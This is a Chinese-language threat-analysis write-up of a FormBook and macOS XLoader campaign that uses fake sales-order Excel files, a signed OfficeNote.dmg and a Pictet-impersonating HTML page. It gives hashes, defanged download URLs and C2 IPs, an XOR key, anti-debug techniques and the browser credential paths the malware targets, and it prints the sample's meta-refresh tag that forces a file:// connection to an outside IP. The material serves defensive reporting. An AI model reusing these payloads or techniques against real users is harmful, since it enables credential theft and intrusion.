# [事件] FormBook与macOS_XLoader跨平台假对账单与签名办公镜像窃密链

* **攻击类型**：密码框诱导 / 跨平台办公诱饵与凭据窃密链（Windows 端假销售订单 Excel 利用 `CVE-2017-0199` 投递 `FormBook`；macOS 端伪装苹果开发者签名应用 `OfficeNote.dmg` 投递 `XLoader`；关联 Web 端零脚本 `meta refresh` 仿银行 HTML 诱骗）
* **活跃时间与地区**：2023 年 7 月起发现新版 macOS `XLoader`（SentinelOne 披露，2023 年 7 月多次提交至 VirusTotal，黑产论坛报价 macOS 版 \$199/月或 \$299/3个月，Windows 版 \$59/月或 \$129/3个月）；2024 年 2 月 27 日捕获关联 Web 端 `f9cb5a9e` 零脚本 HTML 样本；2025 年 6 月 5 日 FortiGuard Labs 披露利用旧版 Office 的 `FormBook` 钓鱼活动（ESET 2025 H2 亦录得配套投递器活动攀升） · 面向全球 Windows 与 macOS 办公终端用户
* **涉事软件与样本**：
  * **Windows `FormBook` 钓鱼链（FortiGuard Labs 披露）**：
    * 伪装销售订单邮件附件 `AprilSAO2025.xls`（SHA-256：`33A1696D69874AD86501F739A0186F0E4C0301B5A45D73DA903F91539C0DB427`）
    * 远程加载脚本 `wef.hta`（URL：`hxxp[:]//172[.]245[.]123[.]32/xampp/hh/wef[.]hta`，SHA-256：`2BFBF6792CA46219259424EFBBBEE09DDBE6AE8FD9426C50AA0326A530AC5B14`；另含短链跳板 `hxxps[:]//agr[.]my/P6bJNr`）
    * AutoIt 加载器 `sihost.exe`（URL：`hxxp[:]//172[.]245[.]123[.]32/199/sihost[.]exe`，SHA-256：`7E16ED31277C31C0370B391A1FC73F77D7F0CD13CC3BAB0EAA9E2F303B6019AF`）
    * 释放加密组件 `springmaker`（SHA-256：`A619B1057BCCB69C4D00366F62EBD6E969935CCA65FA40FDBFE1B95E36BA605D`）及解密后核心窃密载荷 `FormBook`（SHA-256：`3843F96588773E2E463A4DA492C875B3241A4842D0C087A19C948E2BE0898364`）
  * **macOS `XLoader` 变体（SentinelOne 披露）**：
    * 伪装办公生产力应用镜像 `OfficeNote.dmg`（SHA-1：`5946452d1537cf2a0e28c77fa278554ce631223c`）
    * Apple 开发者签名证书：`MAIT JAKHU (54YDV8NU9C)`（签发于 2023 年 7 月 17 日，后被 Apple 吊销，但披露时 Apple XProtect 尚未包含对应阻断特征）
    * Mach-O Dropper（SHA-1：`47cacf7497c92aab6cded8e59d2104215d8fab86`）与 Mach-O Payload（SHA-1：`26fd638334c9c1bd111c528745c10d00aa77249d`、`958147ab54ee433ac57809b0e8fd94f811d523ba`），释放路径 `~/73a470tO` 及用户级 `LaunchAgent`
    * 关联网络外连与掩护域名/IP：`23[.]227.38[.]74`、`62[.]72.14[.]220`、`66[.]29.151[.]121`、`104[.]21.26[.]182`、`104[.]21.32[.]235`、`104[.]21.34[.]62`、`137[.]220.225[.]17`、`142[.]251.163[.]121` 等（共观测到 169 次 DNS 解析与 203 次 HTTP 掩护请求）
  * **关联本地 Web 端零脚本诱导实样（同归档系列）**：
    * 原始文件名 `VOLUPTAS0M.html`（471 字节，冒充瑞士私人银行 `pictet[.]com`），SHA-256：`f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Pikabot-ZeroJS-MetaRefresh-HTML_f9cb5a9eedc3_f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip` 及 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Pikabot-ZeroJS-MetaRefresh-HTML_f9cb5a9eedc3c79d.html`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：伪造销售订单附件、签名办公镜像与仿冒银行 HTML 投递

* **行为序列与强迫交互**：
  1. **Windows 端（`FormBook` 销售订单邮件诱饵）**：攻击者向使用旧版 Microsoft Office（Office 2007/2010/2013/2016）的企业与办公用户发送伪装为“销售订单（sales order）”的钓鱼邮件，催促收件人尽快查收并打开随附的 Excel 文档 `AprilSAO2025.xls`。
  2. **macOS 端（`XLoader` 苹果签名办公镜像）**：针对办公环境 macOS 用户，早期 Java 版 XLoader 受限于系统默认未预装 JRE，新版改用原生 C 与 Objective-C 编写并申请了 Apple 开发者证书 `MAIT JAKHU (54YDV8NU9C)` 签名，打包为标准磁盘镜像 `OfficeNote.dmg` 进行分发，冒充正版办公笔记应用以降低用户及 Gatekeeper 的戒心。
  3. **Web 端关联样本（零 JS 银行伪装附件）**：本地实样（471 字节 HTML）将页面标题 `<title>` 伪装为瑞士私人银行 `pictet[.]com`，正文填充常规拉丁语占位文本（`Molestiae quo explicabo...`），完全不含 `<script>` 标签与输入框，借此绕过聚焦 JavaScript 特征的邮件及网页静态扫描器。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Windows 钓鱼邮件场景）】**
> * 邮件伪装为销售订单（sales order）通知，催促收件人打开附带的 Excel 文件（`AprilSAO2025.xls`）。
>
> **【Web 关联实样网页标题与占位文案】**
> * `<title>pictet[.]com</title>`（冒充瑞士百达私人银行域名）
> * 正文占位文本：`"Molestiae quo explicabo ducimus iusto quaerat..."`

#### 阶段 2：点击打开触发漏洞链、假报错掩护释放或强制协议跳转

* **行为序列与强迫交互**：
  1. **Windows 端（`CVE-2017-0199` 自动检索与执行 HTA）**：受害者在未打补丁的旧版 Excel 中打开 `AprilSAO2025.xls` 后，内嵌 OLE 链接对象向短链 `hxxps[:]//agr[.]my/P6bJNr` 发起 HTTP 请求并经 302 重定向至 `wef.hta`，随后系统通过 COM 对象调用 `mshta.exe` 加载执行该 HTA 脚本。HTA 解码内嵌 Base64 内容后，将 `sihost.exe` 下载至 `%APPDATA%` 目录并运行。
  2. **macOS 端（假弹窗报错麻痹用户）**：受害者挂载 `OfficeNote.dmg` 并运行伪装应用后，界面会直接弹出一条硬编码的栈字符串报错提示，谎称应用无法运行或已损坏，诱导用户误以为安装失败并关闭注意；与此同时，Dropper 在后台静默将载荷写入用户主目录 `~/73a470tO` 并执行。
  3. **Web 端关联样本（`<meta refresh>` 自动跳往裸 IP 共享路径）**：浏览器打开该 471 字节 HTML 的瞬间，`<meta http-equiv="Refresh">` 标签直接将页面零延迟（`content="0"`）重定向至公网裸 IP 路径 `file://85[.]239[.]33[.]149/naams/p3aV[.]txt`，试图触发系统级 SMB/WebDAV 访问并暴露 NTLM 凭据或投递后续载荷。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（macOS `OfficeNote` 假报错界面与 Windows 反调试输出）】**
> * macOS `OfficeNote` 启动后通过栈字符串构造硬编码错误提示窗口，向用户告知该应用程序无法正常工作（"throw an error message indicating that the application is non-functional"）。
> * Windows 端 `sihost.exe` 在检测到调试器时仅输出伪装文本：`"This is a third-party compiled AutoIt script."`（这是一个第三方编译的 AutoIt 脚本。）

#### 阶段 3：隐蔽持久化驻留、反分析对抗与浏览器/剪贴板钩取

* **行为序列与强迫交互**：
  1. **Windows 端（AutoIt 多阶段内存解密）**：`sihost.exe` 先从 `.rsrc` 节读取名为 `SCRIPT` 的 AutoIt 资源并调用 `IsDebuggerPresent` 检测调试环境；确认安全后用 `0x1E` 解密脚本，释放经字符串 `3NQXSHDTVT2DPK06` 异或加密的 `springmaker` 至 `%TEMP%`，再通过 `CallWindowProc` 在内存中解密并执行最终的 `FormBook` 载荷。
  2. **macOS 端（随机化隐藏应用包与 LaunchAgent 驻留）**：`~/73a470tO` 运行后在磁盘创建隐藏目录并构造极简应用包（隐藏目录、应用及可执行文件名称每次运行均随机生成），同时在用户 `~/Library` 下写入 `LaunchAgent` 并附带 `startvalue` 参数以区分首次运行与重启自启。主程序采用 `ptrace` `PT_DENY_ATTACH (0x1f)` 防调试、调用 `sleep` 延迟执行并去除符号表（stripped + `__text` 高熵值）以规避自动化沙箱与静态逆向。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术（本阶段以后台隐蔽驻留与系统级凭据钩取为主）。

#### 阶段 4：跨终端凭据、剪贴板与敏感表单数据批量窃取回传

* **行为序列与强迫交互**：
  1. **Windows `FormBook` 窃密**：全面窃取受害者设备上的登录凭据、键盘击键记录（keystrokes）以及系统剪贴板数据。
  2. **macOS `XLoader` 窃密与烟雾弹外传**：调用 Apple `NSPasteboard` 与 `generalPasteboard` 接口持续窃取剪贴板机密；定向读取浏览器凭据文件，包括 Firefox 的 `~/Library/Application Support/Firefox/Profiles` 下 `login.json` 以及 Google Chrome 的 `~/Library/Application Support/Google/Chrome/Default/Login Data`（Safari 未被列为目标）。外传时通过发起多达 169 次 DNS 查询与 203 次伪装 HTTP 请求混杂真实 C2 通信以干扰网络溯源。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面话术。

---

### 真实样本静态逆向与代码对抗特征

* **Windows `FormBook` 多层解密特征（FortiGuard Labs 逆向还原）**：
  * **OLE URL 绕过格式**：文档内嵌 OLE 对象使用 `@` 符号前冗余字符串混淆真实短链地址，实际指向 `hxxps[:]//agr[.]my/P6bJNr`。
  * **AutoIt 编译特征**：`sihost.exe` 的 `.rsrc` 节 `SCRIPT` 资源以 Aut2Exe 魔数 `A3 48 4B BE 98 6C 4A A9 99 4C 53 0A 86 D6 48 7D` 开头；内置 XOR 密钥 `"3NQXSHDTVT2DPK06"` 还原 `springmaker` 后得到最终 `FormBook` PE 载荷。
* **macOS `XLoader` 原生 Mach-O 对抗特征（SentinelOne 逆向还原）**：
  * **栈字符串（Stack String）**：将假报错提示硬编码拆解在栈上构造，规避静态字符串扫描。
  * **反调试与反分析**：Dropper 与 Payload 均调用 `ptrace(PT_DENY_ATTACH, ...)`（请求码 `0x1f`），配合 `sleep` 延时与高熵值 `__text` 代码段。
  * **定向凭据读取路径**：
    * Firefox：`~/Library/Application Support/Firefox/Profiles/.../login.json`
    * Chrome：`~/Library/Application Support/Google/Chrome/Default/Login Data`
    * 剪贴板 API：`NSPasteboard` / `generalPasteboard`
* **本地 Web 端零脚本实样字节特征（`f9cb5a9eedc3...html`）**：
  * 文件大小仅 471 字节，文件头魔数 `0x3c21444f`（`<!DO`），全文无任何 `<script>` 节点或 `<input type="password">` 表单；仅利用标准 `<title>pictet[.]com</title>` 搭配 `<meta http-equiv="Refresh" content="0; url='file://85[.]239[.]33[.]149/naams/p3aV[.]txt'"/>` 实现跨协议强制外连。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [FortiGuard Labs: How a Malicious Excel File (CVE-2017-0199) Delivers the FormBook (2025)](https://www.fortinet.com/de/blog/threat-research/how-a-malicious-excel-file-cve-2017-0199-delivers-the-formbook-payload)
  * [SentinelOne: XLoader's Latest Trick — New macOS Variant Disguised as Signed OfficeNote App](https://www.sentinelone.com/blog/xloaders-latest-trick-new-macos-variant-disguised-as-signed-officenote-app)
* **真实下载样本**：
  * [MalwareBazaar 样本归档 (`f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827`)](https://bazaar.abuse.ch/sample/f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827/) | 本地路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Pikabot-ZeroJS-MetaRefresh-HTML_f9cb5a9eedc3_f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip`；解包 HTML：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Pikabot-ZeroJS-MetaRefresh-HTML_f9cb5a9eedc3c79d.html`
